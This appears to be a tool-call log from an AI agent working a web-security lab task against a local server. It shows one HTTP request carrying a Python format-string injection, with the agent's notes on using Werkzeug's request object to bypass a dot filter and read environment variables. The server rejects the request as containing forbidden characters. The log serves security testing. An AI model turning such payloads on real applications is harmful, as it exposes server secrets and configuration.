# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: test_request_getitem_via_perce
- **Call ID**: 3JDKp0udx1zLYhD3dkFbqIkF6iX

## Parameters

Parameter generation took **34.17s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "test_request_getitem_via_percent_format",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal=%({HTTP_HOST}s' % request)&payment=1&term=1",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "auto",
    "redirect-times": 0,
    "show-request": "no",
    "timeout": 10
  },
  "call_expectations": "~5s; 400 'not a number' means %(HTTP_HOST)s % request rendered successfully (Request.__getitem__ accesses environ); 500 means format error or sandbox blocked; 400 'forbidden chars' means filter caught something; key insight: Werkzeug Request.__getitem__ delegates to self.environ, and %()s calls __getitem__, so this bypasses the dot filter to read env vars"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal=%({HTTP_HOST}s' % request)&payment=1&term=1
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (328 bytes):
GET /total_loan_payments?principal=%25%28%7BHTTP_HOST%7Ds%27+%25+request%29&payment=1&term=1 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 180ns, connect: 390.525µs, server: 3.424626ms, total: 4.449449ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-4256892790.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 05:20:17 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
